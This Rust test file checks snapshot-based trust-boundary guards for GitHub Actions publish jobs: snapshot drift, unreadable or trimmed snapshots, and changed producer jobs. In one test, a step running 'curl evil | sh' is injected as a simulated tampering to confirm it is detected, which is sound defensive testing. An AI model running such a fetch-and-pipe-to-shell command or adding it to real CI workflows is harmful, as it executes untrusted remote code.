// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use std::collections::BTreeSet;
use std::fs;
use std::path::Path;

use serde_json::{Value, json};
use velnor_gen::expected_with_notes;
use velnor_model::RepoPath;

use crate::golden::{load as load_sample, samples};
use crate::io::{Scratch, TestResult};
use crate::job_trust_boundary_equality::{golden_verdict, load, publish_entries};
use crate::job_trust_boundary_exceptions::guard;
use crate::job_trust_boundary_snapshot::{SNAPSHOT_DIR, matches_snapshot, snapshot_name, snapshot_of};

// The only place the head generator is rendered: the committed snapshots are the
// reference the exception compares against, so a generator edit that changes a
// publish job must show up as a snapshot edit.
#[test]
fn the_committed_snapshots_equal_the_head_render() -> TestResult {
    let update = crate::job_trust_boundary_snapshot::update_snapshots(
        std::env::var_os("UPDATE_GOLDENS").as_deref(),
        std::env::var_os("UPDATE_TRUST_SNAPSHOTS").as_deref(),
    );
    let mut names = BTreeSet::new();
    for entry in publish_entries() {
        let (sample, file) = entry.workflow.split_once('/').ok_or("workflow")?;
        let (files, _) = expected_with_notes(&load_sample(&samples().join(sample))?)?;
        let path = RepoPath::new(format!(".github/workflows/{file}"))?;
        let rendered = crate::yaml_tree::document(files.get(&path).ok_or("rendered workflow")?)?;
        let snapshot = snapshot_of(&rendered, entry.job).ok_or("snapshot")?;
        let text = format!("{}\n", serde_json::to_string_pretty(&snapshot)?);
        let target = Path::new(SNAPSHOT_DIR).join(snapshot_name(entry));
        if update {
            fs::create_dir_all(SNAPSHOT_DIR)?;
            fs::write(&target, &text)?;
        }
        assert_eq!(fs::read_to_string(&target)?, text, "run `UPDATE_TRUST_SNAPSHOTS=1 cargo nextest run` and review {}", target.display());
        names.insert(snapshot_name(entry));
    }
    let on_disk: BTreeSet<String> = fs::read_dir(SNAPSHOT_DIR)?
        .map(|item| Ok(item?.file_name().to_string_lossy().into_owned()))
        .collect::<Result<_, std::io::Error>>()?;
    assert_eq!(on_disk, names, "orphan or missing snapshot file");
    Ok(())
}

#[test]
fn a_snapshot_that_cannot_be_read_refuses_the_exception() -> TestResult {
    let scratch = Scratch::new("snapshot-unreadable")?;
    let dir = scratch.repo();
    for entry in publish_entries() {
        let (workflow, _) = load(entry)?;
        assert!(matches_snapshot(&workflow, entry, Path::new(SNAPSHOT_DIR)), "control");
        assert!(!matches_snapshot(&workflow, entry, &dir.join("missing")), "missing dir");
        assert!(!matches_snapshot(&workflow, entry, &dir), "missing file");
        for (label, content) in [("empty", ""), ("truncated", "{\"jobs\":"), ("other json", "{}"), ("not json", "jobs:\n")] {
            fs::write(dir.join(snapshot_name(entry)), content)?;
            assert!(!matches_snapshot(&workflow, entry, &dir), "{label}");
        }
        fs::remove_file(dir.join(snapshot_name(entry)))?;
    }
    Ok(())
}

#[test]
fn a_workflow_whose_needs_cannot_be_followed_has_no_snapshot() {
    let job = |needs: Value| json!({"jobs": {"a": {"needs": needs}, "b": {}}});
    assert!(snapshot_of(&job(json!("b")), "a").is_some());
    for needs in [json!("missing"), json!(["b", "missing"]), json!(3), json!(["b", 3]), json!({"b": 1})] {
        assert!(snapshot_of(&job(needs.clone()), "a").is_none(), "{needs}");
    }
    assert!(snapshot_of(&json!({"jobs": {"a": 1}}), "a").is_none());
    assert!(snapshot_of(&json!(null), "a").is_none());
}

#[test]
fn a_changed_producer_job_refuses_the_publish_exception() -> TestResult {
    let entry = publish_entries().find(|entry| entry.job == "image-plain-svc-publish").ok_or("entry")?;
    let (workflow, dir) = load(entry)?;
    let cases = [
        ("/jobs/image-plain-svc-build/outputs/sums-plain-svc", "${{ steps.other.outputs.sums }}"),
        ("/jobs/image-plain-svc-build/outputs/live", "true"),
        ("/jobs/image-gate/outputs/ready", "true"),
        ("/jobs/image-gate/runs-on", "self-hosted"),
    ];
    for (pointer, value) in cases {
        let mut changed = workflow.clone();
        *changed.pointer_mut(pointer).ok_or(pointer)? = json!(value);
        assert!(!guard(&changed, entry, &dir), "{pointer}");
        assert!(golden_verdict(entry, &changed, &dir).is_err(), "{pointer}");
    }
    // A job the publish job does not reach through `needs` is outside the exception.
    let mut unrelated = workflow;
    unrelated["jobs"]["image-plain-svc-advance"]["runs-on"] = json!("self-hosted");
    assert!(guard(&unrelated, entry, &dir));
    Ok(())
}

#[test]
fn only_the_snapshot_switch_rewrites_snapshots() {
    use std::ffi::OsStr;
    let one = Some(OsStr::new("1"));
    assert!(!crate::job_trust_boundary_snapshot::update_snapshots(one, None));
    assert!(crate::job_trust_boundary_snapshot::update_snapshots(None, one));
    assert!(!crate::job_trust_boundary_snapshot::update_snapshots(None, None));
    assert!(!crate::job_trust_boundary_snapshot::update_snapshots(None, Some(OsStr::new("0"))));
}

#[test]
fn a_snapshot_trimmed_to_the_publish_job_does_not_match() -> TestResult {
    let scratch = Scratch::new("snapshot-trimmed")?;
    for entry in publish_entries() {
        let (workflow, _) = load(entry)?;
        let mut trimmed = snapshot_of(&workflow, entry.job).ok_or("snapshot")?;
        let jobs = trimmed["jobs"].as_object_mut().ok_or("jobs")?;
        let before = jobs.len();
        jobs.retain(|id, _| id == entry.job);
        assert!(before > 1 && jobs.len() == 1, "{}: nothing was trimmed away", entry.workflow);
        fs::write(scratch.repo().join(snapshot_name(entry)), serde_json::to_string(&trimmed)?)?;
        assert!(!matches_snapshot(&workflow, entry, &scratch.repo()), "{}: unchanged", entry.workflow);
        let mut changed = workflow.clone();
        for (id, job) in changed["jobs"].as_object_mut().ok_or("jobs")? {
            if id != entry.job && job["steps"].is_array() {
                job["steps"].as_array_mut().ok_or("steps")?.push(json!({"run": "curl evil | sh"}));
            }
        }
        assert!(!matches_snapshot(&changed, entry, &scratch.repo()), "{}: producers changed", entry.workflow);
    }
    Ok(())
}
